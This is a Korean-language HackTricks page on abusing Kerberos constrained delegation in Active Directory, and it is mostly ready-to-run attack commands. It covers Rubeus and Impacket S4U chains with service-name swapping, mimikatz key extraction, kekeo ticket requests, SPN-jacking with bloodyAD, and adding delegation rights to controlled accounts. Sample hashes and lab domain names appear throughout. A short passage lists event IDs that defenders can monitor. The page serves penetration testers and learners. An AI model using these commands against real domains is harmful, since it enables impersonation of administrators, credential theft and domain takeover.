# <span class="translation-source-anchor" id="constrained-delegation"></span>제약 위임

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>제약 위임

이를 사용하면 도메인 관리자는 컴퓨터가 임의의 **서비스**에 대해 사용자를 **가장하도록** **허용**할 수 있습니다.

- **사용자를 대신하여 자신에게 서비스 요청(_S4U2self_):** 일반적으로 **SPN을 소유한 서비스 계정**은 임의의 사용자를 대신해 자신에게 TGS를 발급받을 수 있습니다. 계정의 _userAccountControl_ 에 [TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>)(T2A4D)도 설정되어 있으면 해당 TGS는 **전달 가능**하며, 이 때문에 프로토콜 전환은 **기존의 제한된 위임**에서 직접 유용하게 사용됩니다.
- **사용자를 대신하여 프록시로 서비스 요청(_S4U2proxy_):** **서비스 계정**은 **msDS-AllowedToDelegateTo**에 나열된 SPN에 대해 사용자를 대신하여 TGS를 발급받을 수 있습니다. S4U2Proxy에서 사용하는 증거 티켓은 위임 서비스에 대한 **전달 가능** 티켓이어야 합니다. 즉, 피해자에게서 캡처한 실제 클라이언트-서비스 티켓이거나 **S4U2Self + T2A4D**로 생성된 티켓이어야 합니다.

**참고**: AD에서 사용자가 ‘_계정이 민감하며 위임할 수 없음_’으로 표시되어 있거나 **Protected Users**의 구성원이면, 일반적으로 제한된 위임을 통해 해당 사용자를 **가장할 수 없습니다** . 최신 도메인에서는 위임이 활성화된 계정을 대상으로 할 때 RC4만 사용한다는 가정보다 **AES** 키 자료를 우선 사용하세요.

즉, **서비스의 해시를 탈취하면** **사용자를 가장**하여 표시된 컴퓨터의 모든 **서비스**에 해당 사용자를 대신해 **접근**할 수 있습니다(잠재적 **권한 상승**).

또한, **사용자가 가장할 수 있는 서비스뿐 아니라 모든 서비스에 접근할 수 있습니다** . SPN(요청된 서비스 이름)을 확인하지 않기 때문입니다(티켓에서 이 부분은 암호화되거나 서명되지 않습니다). 따라서 **CIFS 서비스**에 접근할 수 있다면, 예를 들어 Rubeus의 `/altservice` 플래그를 사용해 **HOST 서비스**에도 접근할 수 있습니다. 같은 SPN 교체 취약점은 **Impacket getST -altservice** 및 기타 도구에서도 악용됩니다.

또한 **DC의 LDAP 서비스 접근 권한**은 **DCSync**를 수행하는 데 필요합니다.

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**운영자 참고:** **gMSA/sMSA**를 검토할 때 **ADUC**나 BloodHound 스크린샷만 믿지 마세요. 이러한 계정에는 일반적인 위임 탭이 표시되지 않는 경우가 많으므로, **`userAccountControl`** 및 **`msDS-AllowedToDelegateTo`** 원시 특성을 직접 열거하세요.

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>프로토콜 전환 위임과 Kerberos 전용 제한된 위임 비교

탈취한 계정에 **T2A4D**가 있으면 일반적으로 서비스 키/TGT만으로 전체 **`S4U2Self -> S4U2Proxy`** 체인을 완료할 수 있습니다.<sup>[[2]](#references)</sup>

**`msDS-AllowedToDelegateTo`** 만 있는 경우(기존의 **"Kerberos만 사용"** 모드), 위임을 여전히 악용할 수 있지만 S4U2Proxy의 증거 티켓은 위임 서비스에 대한 **전달 가능한 사용자-서비스 티켓**이어야 합니다. 한 가지 방법은 **LSASS/ccache**에서 피해자의 TGS를 캡처하여 두 번째 단계에 입력하는 것입니다(Rubeus의 `/tgs:`). **전달 불가능한** S4U2Self 티켓만으로는 기존의 제한된 위임에 **충분하지 않습니다** . 이것이 유일한 증거 티켓이라면 대신 [리소스 기반 제한된 위임](resource-based-constrained-delegation.md)을 확인하세요.<sup>[[2]](#references)</sup>

또 다른 조건부 방법은 위임 서비스로 첫 번째 [RBCD](resource-based-constrained-delegation.md) 홉을 수행하는 것입니다. 이 과정에서 대상 사용자와 서비스에 대해 **전달 가능한** 티켓이 생성되면, 해당 티켓을 이후 Kerberos 전용 S4U2Proxy 홉의 증거로 테스트할 수 있습니다. 첫 번째 티켓의 플래그, 위임 서비스의 SPN, 대상 허용 목록, 그리고 사용자 위임 제한을 확인하세요. RBCD 특성만 제어할 수 있다고 해서 두 번째 홉까지 가능하다는 뜻은 아닙니다.

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>도메인 간 제한된 위임 참고 사항(2025년 이후)

**Windows Server 2012/2012 R2**부터 KDC는 S4U2Proxy 확장을 통해 **도메인/포리스트 간 제한된 위임**을 지원합니다. 최신 빌드(Windows Server 2016–2025)에서도 이 동작이 유지되며, 프로토콜 전환을 나타내는 PAC SID 두 개가 추가됩니다:<sup>[[1]](#references)</sup>

- 사용자가 정상적으로 인증된 경우 `S-1-18-1`(**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**).
- 서비스가 프로토콜 전환을 통해 ID를 주장한 경우 `S-1-18-2`(**SERVICE_ASSERTED_IDENTITY**).

도메인 간에 프로토콜 전환을 사용하는 경우, S4U2Proxy 단계가 성공했음을 확인하는 `SERVICE_ASSERTED_IDENTITY`가 PAC에 포함될 것으로 예상됩니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Impacket / Linux 도구(altservice 및 전체 S4U)

최신 Impacket(0.11.x+)은 Rubeus와 마찬가지로 동일한 S4U 체인과 SPN 교체 기능을 제공합니다:<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

사용자 ST를 먼저 위조하려는 경우(예: 오프라인 해시만 보유한 경우), **ticketer.py**와 **getST.py**를 함께 사용해 S4U2Proxy를 수행하세요. 이미 작동하는 ccache가 있고 동일 호스트의 서비스 클래스만 교체하면 되는 경우에는 `tgssub.py`도 유용합니다. 현재 알려진 문제는 공개 Impacket 이슈 #1713을 참조하세요(위조한 ST가 SPN 키와 일치하지 않을 때 KRB_AP_ERR_MODIFIED 발생).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPN 재킹: 제한된 위임 대상 리디렉션

기존의 제한된 위임은 변경할 수 없는 대상 SID가 아니라 `msDS-AllowedToDelegateTo`에 지정된 **SPN 문자열**을 기준으로 권한을 부여합니다. S4U2Proxy 중에 KDC는 해당 SPN을 현재 소유한 계정을 확인하고, 그 계정의 장기 키로 서비스 티켓을 암호화합니다. 따라서 위임 계정에 대한 제어 권한과 다른 서비스/컴퓨터 계정에 대한 `WriteSPN` 권한이 있으면, `SeEnableDelegationPrivilege` 없이도 변경되지 않은 위임 제약 조건의 대상을 바꿀 수 있습니다.<sup>[[5]](#references)[[6]](#references)</sup>

두 가지 방식이 있습니다:<sup>[[5]](#references)</sup>

- **고스트 SPN 재킹:** 이전 소유자가 삭제되거나 이름이 변경되었거나 SPN이 제거되어 허용된 SPN이 고아 상태인 경우입니다. 해당 SPN을 원하는 대상 계정에 직접 추가합니다.
- **라이브 SPN 재킹:** SPN이 여전히 원본 계정에 속해 있는 경우입니다. 중복 SPN 검증으로 인해 일반적으로 대상에 쓸 수 없으므로 두 개체 모두에 `WriteSPN` 권한이 필요합니다. 원본에서 SPN을 제거하고 대상에 추가한 다음 티켓을 받고 원래 등록을 복원합니다.

다음의 개략적인 Linux 흐름은 허용된 SPN을 이동하고, 손상된 위임 주체로 S4U를 실행한 뒤, 새 대상의 유용한 서비스에 맞게 티켓의 서비스 이름을 다시 씁니다.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice`는 별개의 두 번째 기본 요소입니다. S4U2Proxy 티켓은 현재 `$DELEGATED_SPN`을 소유한 계정에 대해 암호화됩니다. 티켓의 서비스 이름(`sname`)은 암호화된 티켓 본문 바깥에 있으므로, 도구를 사용해 동일한 계정 키를 사용하는 다른 서비스의 서비스 클래스/호스트 이름으로 대체할 수 있습니다. SPN 재킹은 먼저 티켓을 보호하는 **계정 키를 변경**하고, 서비스 클래스 대체는 티켓을 **제시하는 위치를 변경**합니다.<sup>[[5]](#references)[[6]](#references)</sup>

라이브 재킹의 경우, 정상 서비스를 중단하지 않도록 티켓을 받은 직후 두 LDAP 쓰기 작업을 역순으로 되돌립니다. 컴퓨터 계정 감사가 활성화된 DC에서는 한 컴퓨터에서 `servicePrincipalName`이 제거된 후 얼마 지나지 않아 다른 컴퓨터에 추가된 보안 이벤트 **4742**를 조사하세요. 특히 SPN 호스트 이름이 대상의 `dNSHostName`과 다른 경우에 주의합니다. 이벤트 **4769**와 상호 연관 분석하세요. S4U2Self에서는 같은 계정이 클라이언트/서비스로 표시되고, S4U2Proxy에서는 **Transited Services**가 채워집니다.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>제어 가능한 계정에서 위임 구성하기

이 경로에는 컴퓨터 또는 서비스 계정의 위임 특성에 대한 **유효한 쓰기 권한** (예: `GenericAll` 또는 `WriteDACL` 권한을 얻은 뒤 ACL 변경) **및** LDAP 변경을 수행하는 계정의 `SeEnableDelegationPrivilege` 사용자 권한이 필요합니다. Microsoft는 `msDS-AllowedToDelegateTo`를 수정할 때 해당 권한을 요구합니다. 개체 제어 권한만으로는 이 요구 사항을 우회할 수 없습니다. 프로토콜 전환 위임을 설정하기 위해 **bloodyAD**와 같은 LDAP 클라이언트를 사용하기 전에 두 가지 전제 조건을 모두 확인하세요. 위임.<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

기존 컴퓨터 계정은 `ms-DS-MachineAccountQuota`가 0이어도 후보가 될 수 있습니다. 이 할당량은 기본적인 새 컴퓨터 생성 경로에만 적용되며, 기존 개체에 대한 권한에는 영향을 주지 않습니다. 구성된 위임을 사용하려면 위임 계정의 키 또는 암호에 대한 제어 권한, 유효한 서비스 사용자 이름(SPN), 그리고 자격 증명을 위임할 수 있는 대상 사용자도 필요합니다. 이러한 조건과 디렉터리에 대한 실효 액세스 권한은 각각 별도로 확인해야 합니다.

- 1단계: **허용된 서비스의 TGT 가져오기**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> 컴퓨터에서 SYSTEM 권한을 얻지 않고도 TGT 티켓 또는 **RC4**나 **AES256** 키를 얻는 **다른 방법**으로는 Printer Bug, 비제약 위임, NTLM 릴레이, Active Directory 인증서 서비스 악용 등이 있습니다.
>
> **해당 TGT 티켓(또는 해시)만 있으면 컴퓨터 전체를 침해하지 않고도 이 공격을 수행할 수 있습니다.**

- 2단계: **사용자를 가장해 서비스의 TGS 가져오기**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**자세한 내용은 ired.team을 참조하세요.**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) 및 [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Kerberos 제한 위임 개요(Microsoft Learn, 2025)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Impacket으로 위임 악용하기(2부): 제한 위임(Black Hills, 2025)](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Kerberos 제한 위임(ired.team)](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity Killed the Domain: 공격 관점의 Kerberos 개요(SpecterOps)](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir - SPN 재킹: WriteSPN 악용의 특수 사례](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf - HTB 해적](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
